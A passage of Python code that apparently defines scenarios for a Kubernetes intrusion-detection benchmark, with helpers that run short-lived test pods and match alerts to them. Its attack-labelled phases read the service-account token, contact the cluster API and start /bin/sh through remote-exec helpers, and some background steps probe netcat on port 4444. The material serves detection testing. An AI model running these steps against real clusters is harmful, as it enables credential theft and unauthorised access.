            "family": "benign_workload_trace",
            "subfamily": "ops_loop_background_trace",
            "phases": [
                {"name": "loop1_etc", "role": "background", "command": "ls /etc >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop1_host", "role": "background", "command": "cat /etc/hostname >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop1_tmp", "role": "background", "command": "find /tmp -maxdepth 1 >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop1_web", "role": "background", "command": "wget -T 2 -O - http://example.com >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop2_tmp", "role": "background", "command": "ls /tmp >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop2_root", "role": "background", "command": "ls /root >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop2_etc", "role": "background", "command": "ls /etc >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop2_host", "role": "background", "command": "cat /etc/hostname >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop3_tmp", "role": "background", "command": "find /tmp -maxdepth 1 >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop3_web", "role": "background", "command": "wget -T 2 -O - http://example.com >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop3_root", "role": "background", "command": "ls /root >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop3_tmp_list", "role": "background", "command": "ls /tmp >/dev/null 2>&1 || true"},
            ],
            "detection_window": 16.0,
        },
        {
            "scenario_id": "benign-k8s-loop-trace",
            "label": "benign",
            "family": "benign_workload_trace",
            "subfamily": "k8s_loop_background_trace",
            "pod_labels": {
                "app": "k8s-loop",
                "thesis.role": "ops",
                "thesis.lifecycle": "steady",
                "thesis.expected_control_plane_access": "true",
                "thesis.expected_k8s_credentials_access": "true",
            },
            "phases": [
                {"name": "loop1_sa", "role": "background", "command": "ls /var/run/secrets/kubernetes.io/serviceaccount/ >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop1_ns", "role": "background", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/namespace >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop1_ca", "role": "background", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop1_version", "role": "background", "command": "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/version >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop2_readyz", "role": "background", "command": "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/readyz >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop2_port", "role": "background", "command": "nc -z 127.0.0.1 443 >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop2_token_presence", "role": "background", "command": "TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null || true); test -n \"$TOKEN\" >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop2_version", "role": "background", "command": "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/version >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop3_sa", "role": "background", "command": "ls /var/run/secrets/kubernetes.io/serviceaccount/ >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop3_ns", "role": "background", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/namespace >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop3_port", "role": "background", "command": "nc -z 127.0.0.1 443 >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop3_version", "role": "background", "command": "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/version >/dev/null 2>&1 || true"},
            ],
            "detection_window": 16.0,
        },
        {
            "scenario_id": "token-attack-loop-trace",
            "label": "suspicious",
            "family": "credential_access",
            "subfamily": "k8s_loop_trace_insertion",
            "phases": [
                {"name": "loop1_sa", "role": "background", "command": "ls /var/run/secrets/kubernetes.io/serviceaccount/ >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop1_ns", "role": "background", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/namespace >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop1_ca", "role": "background", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop1_version", "role": "background", "command": "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/version >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop2_readyz", "role": "background", "command": "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/readyz >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop2_port", "role": "background", "command": "nc -z 127.0.0.1 443 >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop2_token_presence", "role": "background", "command": "TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null || true); test -n \"$TOKEN\" >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop2_version", "role": "background", "command": "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/version >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop3_sa", "role": "background", "command": "ls /var/run/secrets/kubernetes.io/serviceaccount/ >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "token_read", "role": "attack", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/token >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "api_contact", "role": "attack", "command": _k8s_api_contact_with_fallback(), "sleep_after_s": 1.0},
                {"name": "post_tmp", "role": "post", "command": "ls /tmp >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "post_host", "role": "post", "command": "cat /etc/hostname >/dev/null 2>&1 || true"},
            ],
            "detection_window": 16.0,
        },
        {
            "scenario_id": "remote-exec-loop-trace",
            "label": "suspicious",
            "family": "remote_exec",
            "subfamily": "remote_exec_loop_trace_insertion",
            "phases": [
                {"name": "loop1_etc", "role": "background", "command": "ls /etc >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop1_host", "role": "background", "command": "cat /etc/hostname >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop1_tmp", "role": "background", "command": "find /tmp -maxdepth 1 >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop1_probe", "role": "background", "command": "nc -z 127.0.0.1 4444 >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop2_nc", "role": "background", "command": "which nc >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop2_tmp", "role": "background", "command": "ls /tmp >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop2_host", "role": "background", "command": "cat /etc/hostname >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop2_etc", "role": "background", "command": "ls /etc >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "loop3_probe", "role": "background", "command": "nc -z 127.0.0.1 4444 >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "remote_exec", "role": "attack", "command": _remote_exec_with_fallback("/bin/sh"), "sleep_after_s": 1.0},
                {"name": "remote_exec_variant", "role": "attack", "command": _remote_exec_with_fallback("/bin/echo"), "sleep_after_s": 1.0},
                {"name": "post_tmp", "role": "post", "command": "ls /tmp >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "post_done", "role": "post", "command": "echo done >/dev/null 2>&1 || true"},
            ],
            "detection_window": 16.0,
        },
        {
            "scenario_id": "benign-irregular-idle-trace",
            "label": "benign",
            "family": "benign_workload_trace",
            "subfamily": "irregular_idle_background_trace",
            "phases": [
                {"name": "boot_etc", "role": "background", "command": "ls /etc >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "boot_host", "role": "background", "command": "cat /etc/hostname >/dev/null 2>&1 || true", "sleep_after_s": 3.0},
                {"name": "idle_a", "role": "background", "command": "sleep 3", "sleep_after_s": 1.0},
                {"name": "tmp_probe", "role": "background", "command": "find /tmp -maxdepth 1 >/dev/null 2>&1 || true", "sleep_after_s": 4.0},
                {"name": "idle_b", "role": "background", "command": "sleep 4", "sleep_after_s": 1.0},
                {"name": "web_fetch", "role": "background", "command": "wget -T 2 -O - http://example.com >/dev/null 2>&1 || true", "sleep_after_s": 2.0},
                {"name": "idle_c", "role": "background", "command": "sleep 5", "sleep_after_s": 1.0},
                {"name": "root_list", "role": "background", "command": "ls /root >/dev/null 2>&1 || true", "sleep_after_s": 3.0},
                {"name": "idle_d", "role": "background", "command": "sleep 4", "sleep_after_s": 1.0},
                {"name": "tmp_list", "role": "background", "command": "ls /tmp >/dev/null 2>&1 || true"},
            ],
            "detection_window": 20.0,
        },
        {
            "scenario_id": "benign-k8s-irregular-idle-trace",
            "label": "benign",
            "family": "benign_workload_trace",
            "subfamily": "k8s_irregular_idle_trace",
            "pod_labels": {
                "app": "k8s-irregular",
                "thesis.role": "ops",
                "thesis.lifecycle": "steady",
                "thesis.expected_control_plane_access": "true",
                "thesis.expected_k8s_credentials_access": "true",
            },
            "phases": [
                {"name": "sa_list", "role": "background", "command": "ls /var/run/secrets/kubernetes.io/serviceaccount/ >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "ns_read", "role": "background", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/namespace >/dev/null 2>&1 || true", "sleep_after_s": 4.0},
                {"name": "idle_a", "role": "background", "command": "sleep 4", "sleep_after_s": 1.0},
                {"name": "ca_read", "role": "background", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt >/dev/null 2>&1 || true", "sleep_after_s": 3.0},
                {"name": "version_probe", "role": "background", "command": "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/version >/dev/null 2>&1 || true", "sleep_after_s": 5.0},
                {"name": "idle_b", "role": "background", "command": "sleep 5", "sleep_after_s": 1.0},
                {"name": "token_presence", "role": "background", "command": "TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null || true); test -n \"$TOKEN\" >/dev/null 2>&1 || true", "sleep_after_s": 3.0},
                {"name": "port_probe", "role": "background", "command": "nc -z 127.0.0.1 443 >/dev/null 2>&1 || true", "sleep_after_s": 4.0},
                {"name": "idle_c", "role": "background", "command": "sleep 4", "sleep_after_s": 1.0},
                {"name": "version_repeat", "role": "background", "command": "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/version >/dev/null 2>&1 || true"},
            ],
            "detection_window": 20.0,
        },
        {
            "scenario_id": "token-attack-irregular-idle-trace",
            "label": "suspicious",
            "family": "credential_access",
            "subfamily": "k8s_irregular_idle_trace_insertion",
            "phases": [
                {"name": "sa_list", "role": "background", "command": "ls /var/run/secrets/kubernetes.io/serviceaccount/ >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "ns_read", "role": "background", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/namespace >/dev/null 2>&1 || true", "sleep_after_s": 4.0},
                {"name": "idle_a", "role": "background", "command": "sleep 4", "sleep_after_s": 1.0},
                {"name": "ca_read", "role": "background", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt >/dev/null 2>&1 || true", "sleep_after_s": 3.0},
                {"name": "version_probe", "role": "background", "command": "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/version >/dev/null 2>&1 || true", "sleep_after_s": 5.0},
                {"name": "idle_b", "role": "background", "command": "sleep 5", "sleep_after_s": 1.0},
                {"name": "token_presence", "role": "background", "command": "TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null || true); test -n \"$TOKEN\" >/dev/null 2>&1 || true", "sleep_after_s": 3.0},
                {"name": "token_read", "role": "attack", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/token >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "api_contact", "role": "attack", "command": _k8s_api_contact_with_fallback(), "sleep_after_s": 2.0},
                {"name": "idle_c", "role": "post", "command": "sleep 4", "sleep_after_s": 1.0},
                {"name": "post_tmp", "role": "post", "command": "ls /tmp >/dev/null 2>&1 || true"},
            ],
            "detection_window": 20.0,
        },
        {
            "scenario_id": "remote-exec-irregular-idle-trace",
            "label": "suspicious",
            "family": "remote_exec",
            "subfamily": "remote_exec_irregular_idle_trace_insertion",
            "phases": [
                {"name": "boot_etc", "role": "background", "command": "ls /etc >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "boot_host", "role": "background", "command": "cat /etc/hostname >/dev/null 2>&1 || true", "sleep_after_s": 3.0},
                {"name": "idle_a", "role": "background", "command": "sleep 3", "sleep_after_s": 1.0},
                {"name": "tmp_probe", "role": "background", "command": "find /tmp -maxdepth 1 >/dev/null 2>&1 || true", "sleep_after_s": 4.0},
                {"name": "probe_nc", "role": "background", "command": "nc -z 127.0.0.1 4444 >/dev/null 2>&1 || true", "sleep_after_s": 3.0},
                {"name": "idle_b", "role": "background", "command": "sleep 5", "sleep_after_s": 1.0},
                {"name": "which_nc", "role": "background", "command": "which nc >/dev/null 2>&1 || true", "sleep_after_s": 3.0},
                {"name": "remote_exec", "role": "attack", "command": _remote_exec_with_fallback("/bin/sh"), "sleep_after_s": 1.0},
                {"name": "remote_exec_variant", "role": "attack", "command": _remote_exec_with_fallback("/bin/echo"), "sleep_after_s": 2.0},
                {"name": "idle_c", "role": "post", "command": "sleep 4", "sleep_after_s": 1.0},
                {"name": "post_tmp", "role": "post", "command": "ls /tmp >/dev/null 2>&1 || true"},
            ],
            "detection_window": 20.0,
        },
        {
            "scenario_id": "benign-webapp-lifecycle-trace",
            "label": "benign",
            "family": "benign_workload_trace",
            "subfamily": "webapp_lifecycle_trace",
            "phases": [
                {"name": "init_etc", "role": "background", "command": "ls /etc >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "init_host", "role": "background", "command": "cat /etc/hostname >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "cache_scan", "role": "background", "command": "find /tmp -maxdepth 1 >/dev/null 2>&1 || true", "sleep_after_s": 2.0},
                {"name": "health_fetch", "role": "background", "command": "wget -T 2 -O - http://example.com >/dev/null 2>&1 || true", "sleep_after_s": 3.0},
                {"name": "config_read", "role": "background", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/namespace >/dev/null 2>&1 || true", "sleep_after_s": 2.0},
                {"name": "idle_a", "role": "background", "command": "sleep 4", "sleep_after_s": 1.0},
                {"name": "refresh_cache", "role": "background", "command": "ls /tmp >/dev/null 2>&1 || true", "sleep_after_s": 2.0},
                {"name": "rotate_probe", "role": "background", "command": "find /tmp -maxdepth 1 >/dev/null 2>&1 || true", "sleep_after_s": 3.0},
                {"name": "idle_b", "role": "background", "command": "sleep 5", "sleep_after_s": 1.0},
                {"name": "final_fetch", "role": "background", "command": "wget -T 2 -O - http://example.com >/dev/null 2>&1 || true", "sleep_after_s": 2.0},
                {"name": "cleanup_root", "role": "background", "command": "ls /root >/dev/null 2>&1 || true"},
            ],
            "detection_window": 22.0,
        },
        {
            "scenario_id": "benign-k8s-maintenance-workflow-trace",
            "label": "benign",
            "family": "benign_workload_trace",
            "subfamily": "k8s_maintenance_workflow_trace",
            "pod_labels": {
                "app": "k8s-maintenance",
                "thesis.role": "maintenance",
                "thesis.lifecycle": "steady",
                "thesis.expected_control_plane_access": "true",
                "thesis.expected_k8s_credentials_access": "true",
            },
            "phases": [
                {"name": "discover_sa", "role": "background", "command": "ls /var/run/secrets/kubernetes.io/serviceaccount/ >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "read_namespace", "role": "background", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/namespace >/dev/null 2>&1 || true", "sleep_after_s": 2.0},
                {"name": "read_ca", "role": "background", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt >/dev/null 2>&1 || true", "sleep_after_s": 3.0},
                {"name": "version_check", "role": "background", "command": "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/version >/dev/null 2>&1 || true", "sleep_after_s": 2.0},
                {"name": "idle_a", "role": "background", "command": "sleep 4", "sleep_after_s": 1.0},
                {"name": "readyz_check", "role": "background", "command": "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/readyz >/dev/null 2>&1 || true", "sleep_after_s": 2.0},
                {"name": "port_probe", "role": "background", "command": "nc -z 127.0.0.1 443 >/dev/null 2>&1 || true", "sleep_after_s": 3.0},
                {"name": "token_presence", "role": "background", "command": "TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null || true); test -n \"$TOKEN\" >/dev/null 2>&1 || true", "sleep_after_s": 2.0},
                {"name": "idle_b", "role": "background", "command": "sleep 5", "sleep_after_s": 1.0},
                {"name": "final_version", "role": "background", "command": "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/version >/dev/null 2>&1 || true"},
            ],
            "detection_window": 22.0,
        },
        {
            "scenario_id": "webapp-token-abuse-workflow-trace",
            "label": "suspicious",
            "family": "credential_access",
            "subfamily": "webapp_workflow_token_insertion",
            "attack_tolerance_s": 1.5,
            "phases": [
                {"name": "init_etc", "role": "background", "command": "ls /etc >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "init_host", "role": "background", "command": "cat /etc/hostname >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "cache_scan", "role": "background", "command": "find /tmp -maxdepth 1 >/dev/null 2>&1 || true", "sleep_after_s": 2.0},
                {"name": "health_fetch", "role": "background", "command": "wget -T 2 -O - http://example.com >/dev/null 2>&1 || true", "sleep_after_s": 3.0},
                {"name": "config_read", "role": "background", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/namespace >/dev/null 2>&1 || true", "sleep_after_s": 2.0},
                {"name": "idle_a", "role": "background", "command": "sleep 4", "sleep_after_s": 1.0},
                {"name": "refresh_cache", "role": "background", "command": "ls /tmp >/dev/null 2>&1 || true", "sleep_after_s": 2.0},
                {"name": "token_read", "role": "attack", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/token >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "api_contact", "role": "attack", "command": _k8s_api_contact_with_fallback(), "sleep_after_s": 2.0},
                {"name": "idle_b", "role": "post", "command": "sleep 4", "sleep_after_s": 1.0},
                {"name": "cleanup_root", "role": "post", "command": "ls /root >/dev/null 2>&1 || true"},
            ],
            "detection_window": 22.0,
        },
        {
            "scenario_id": "maintenance-remote-exec-workflow-trace",
            "label": "suspicious",
            "family": "remote_exec",
            "subfamily": "maintenance_workflow_remote_exec_insertion",
            "attack_tolerance_s": 2.0,
            "phases": [
                {"name": "discover_sa", "role": "background", "command": "ls /var/run/secrets/kubernetes.io/serviceaccount/ >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "read_namespace", "role": "background", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/namespace >/dev/null 2>&1 || true", "sleep_after_s": 2.0},
                {"name": "read_ca", "role": "background", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt >/dev/null 2>&1 || true", "sleep_after_s": 3.0},
                {"name": "version_check", "role": "background", "command": "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/version >/dev/null 2>&1 || true", "sleep_after_s": 2.0},
                {"name": "idle_a", "role": "background", "command": "sleep 4", "sleep_after_s": 1.0},
                {"name": "port_probe", "role": "background", "command": "nc -z 127.0.0.1 4444 >/dev/null 2>&1 || true", "sleep_after_s": 2.0},
                {"name": "which_nc", "role": "background", "command": "which nc >/dev/null 2>&1 || true", "sleep_after_s": 3.0},
                {"name": "remote_exec", "role": "attack", "command": _remote_exec_with_fallback("/bin/sh"), "sleep_after_s": 1.5},
                {"name": "remote_exec_variant", "role": "attack", "command": _remote_exec_with_fallback("/bin/echo"), "sleep_after_s": 2.0},
                {"name": "idle_b", "role": "post", "command": "sleep 4", "sleep_after_s": 1.0},
                {"name": "final_version", "role": "post", "command": "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/version >/dev/null 2>&1 || true"},
            ],
            "detection_window": 22.0,
        },
        {
            "scenario_id": "benign-api-worker-service-trace",
            "label": "benign",
            "family": "benign_workload_trace",
            "subfamily": "api_worker_service_trace",
            "phases": [
                {"name": "boot_etc", "role": "background", "command": "ls /etc >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "boot_host", "role": "background", "command": "cat /etc/hostname >/dev/null 2>&1 || true", "sleep_after_s": 2.0},
                {"name": "cache_scan", "role": "background", "command": "find /tmp -maxdepth 1 >/dev/null 2>&1 || true", "sleep_after_s": 2.0},
                {"name": "idle_a", "role": "background", "command": "sleep 6", "sleep_after_s": 1.0},
                {"name": "health_fetch", "role": "background", "command": "wget -T 2 -O - http://example.com >/dev/null 2>&1 || true", "sleep_after_s": 2.0},
                {"name": "idle_b", "role": "background", "command": "sleep 5", "sleep_after_s": 1.0},
                {"name": "tmp_refresh", "role": "background", "command": "ls /tmp >/dev/null 2>&1 || true", "sleep_after_s": 2.0},
                {"name": "idle_c", "role": "background", "command": "sleep 5", "sleep_after_s": 1.0},
                {"name": "web_fetch", "role": "background", "command": "wget -T 2 -O - http://example.com >/dev/null 2>&1 || true", "sleep_after_s": 2.0},
                {"name": "post_root", "role": "background", "command": "ls /root >/dev/null 2>&1 || true"},
            ],
            "detection_window": 24.0,
        },
        {
            "scenario_id": "benign-batch-maintenance-service-trace",
            "label": "benign",
            "family": "benign_workload_trace",
            "subfamily": "batch_maintenance_service_trace",
            "pod_labels": {
                "thesis.role": "maintenance",
                "thesis.expected_control_plane_access": "true",
            },
            "phases": [
                {"name": "discover_sa", "role": "background", "command": "ls /var/run/secrets/kubernetes.io/serviceaccount/ >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "read_ns", "role": "background", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/namespace >/dev/null 2>&1 || true", "sleep_after_s": 2.0},
                {"name": "idle_a", "role": "background", "command": "sleep 6", "sleep_after_s": 1.0},
                {"name": "version_probe", "role": "background", "command": "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/version >/dev/null 2>&1 || true", "sleep_after_s": 2.0},
                {"name": "idle_b", "role": "background", "command": "sleep 5", "sleep_after_s": 1.0},
                {"name": "readyz_probe", "role": "background", "command": "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/readyz >/dev/null 2>&1 || true", "sleep_after_s": 2.0},
                {"name": "idle_c", "role": "background", "command": "sleep 5", "sleep_after_s": 1.0},
                {"name": "token_presence", "role": "background", "command": "TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null || true); test -n \"$TOKEN\" >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "post_port_probe", "role": "background", "command": "nc -z 127.0.0.1 443 >/dev/null 2>&1 || true"},
            ],
            "detection_window": 24.0,
        },
        {
            "scenario_id": "startup-token-refresh-trace",
            "label": "benign",
            "family": "benign_drift_vs_steady_attack",
            "subfamily": "startup_token_refresh",
            "benchmark_block": "macro_value",
            "pod_labels": {
                "thesis.role": "maintenance",
                "thesis.lifecycle": "startup",
                "thesis.expected_k8s_credentials_access": "true",
            },
            "phases": [
                {"name": "boot_sa_list", "role": "background", "command": "ls /var/run/secrets/kubernetes.io/serviceaccount/ >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "boot_ns", "role": "background", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/namespace >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "startup_token_read", "role": "attack", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/token >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "startup_version", "role": "attack", "command": "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc.cluster.local/api >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "post_idle", "role": "post", "command": "sleep 4", "sleep_after_s": 1.0},
                {"name": "post_fetch", "role": "post", "command": "wget -T 2 -O - http://example.com >/dev/null 2>&1 || true"},
            ],
            "detection_window": 14.0,
        },
        {
            "scenario_id": "steady-token-abuse-trace",
            "label": "suspicious",
            "family": "benign_drift_vs_steady_attack",
            "subfamily": "steady_state_token_abuse",
            "benchmark_block": "macro_value",
            "pod_labels": {
                "thesis.role": "webapp",
                "thesis.lifecycle": "steady",
            },
            "phases": [
                {"name": "steady_boot_etc", "role": "background", "command": "ls /etc >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "steady_host", "role": "background", "command": "cat /etc/hostname >/dev/null 2>&1 || true", "sleep_after_s": 2.0},
                {"name": "steady_fetch", "role": "background", "command": "wget -T 2 -O - http://example.com >/dev/null 2>&1 || true", "sleep_after_s": 3.0},
                {"name": "steady_idle", "role": "background", "command": "sleep 5", "sleep_after_s": 1.0},
                {"name": "late_token_read", "role": "attack", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/token >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "late_api_contact", "role": "attack", "command": _k8s_api_contact_with_fallback(), "sleep_after_s": 1.0},
                {"name": "post_idle", "role": "post", "command": "sleep 4", "sleep_after_s": 1.0},
                {"name": "post_tmp", "role": "post", "command": "ls /tmp >/dev/null 2>&1 || true"},
            ],
            "detection_window": 16.0,
        },
    ]
    for scenario in scenarios:
        scenario.setdefault("benchmark_block", "general")
    return scenarios


def create_temp_pod(
    namespace: str,
    pod_name: str,
    image: str = "busybox:1.36",
    node_name: str | None = None,
    pod_labels: dict[str, str] | None = None,
    pod_annotations: dict[str, str] | None = None,
    host_network: bool = False,
    service_account: str | None = None,
) -> None:
    subprocess.run(
        ["kubectl", "delete", "pod", pod_name, "-n", namespace, "--ignore-not-found=true", "--wait=false"],
        check=False,
        capture_output=True,
        text=True,
        timeout=30,
    )
    run_command = [
        "kubectl",
        "run",
        pod_name,
        "-n",
        namespace,
        f"--image={image}",
        "--image-pull-policy=IfNotPresent",
        "--restart=Never",
    ]
    if node_name or pod_labels or pod_annotations or host_network or service_account:
        overrides = {
            "apiVersion": "v1",
            "metadata": {},
            "spec": {
            },
        }
        if node_name:
            overrides["spec"]["nodeName"] = node_name
        if host_network:
            overrides["spec"]["hostNetwork"] = True
        if service_account:
            overrides["spec"]["serviceAccountName"] = service_account
        if pod_labels:
            overrides["metadata"]["labels"] = dict(pod_labels)
        if pod_annotations:
            overrides["metadata"]["annotations"] = dict(pod_annotations)
        run_command.extend(["--overrides", json.dumps(overrides, ensure_ascii=True)])
    run_command.extend(
        [
            "--",
            "/bin/sh",
            "-c",
            "sleep 120",
        ]
    )
    subprocess.run(
        run_command,
        check=True,
        capture_output=True,
        text=True,
        timeout=30,
    )
    subprocess.run(
        ["kubectl", "wait", "--for=condition=Ready", f"pod/{pod_name}", "-n", namespace, "--timeout=60s"],
        check=True,
        capture_output=True,
        text=True,
        timeout=70,
    )


def delete_temp_pod(namespace: str, pod_name: str) -> None:
    try:
        subprocess.run(
            [
                "kubectl",
                "delete",
                "pod",
                pod_name,
                "-n",
                namespace,
                "--ignore-not-found=true",
                "--grace-period=0",
                "--force",
            ],
            check=False,
            capture_output=True,
            text=True,
            timeout=60,
        )
    except Exception:
        pass


def get_pod_container_id(namespace: str, pod_name: str) -> str:
    result = subprocess.run(
        [
            "kubectl",
            "get",
            "pod",
            pod_name,
            "-n",
            namespace,
            "-o",
            "jsonpath={.status.containerStatuses[0].containerID}",
        ],
        capture_output=True,
        text=True,
        timeout=20,
        check=True,
    )
    container_id = (result.stdout or "").strip()
    if "://" in container_id:
        container_id = container_id.split("://", 1)[1]
    return container_id.strip()


def alert_matches_workload(alert: dict[str, Any], namespace: str, pod_name: str, container_id: str) -> bool:
    raw = alert.get("raw", "")
    if f"k8s_pod_name={pod_name}" in raw and f"k8s_ns_name={namespace}" in raw:
        return True
    short_id = container_id[:12]
    return bool(container_id and (f"container_id={container_id}" in raw or f"container_id={short_id}" in raw))
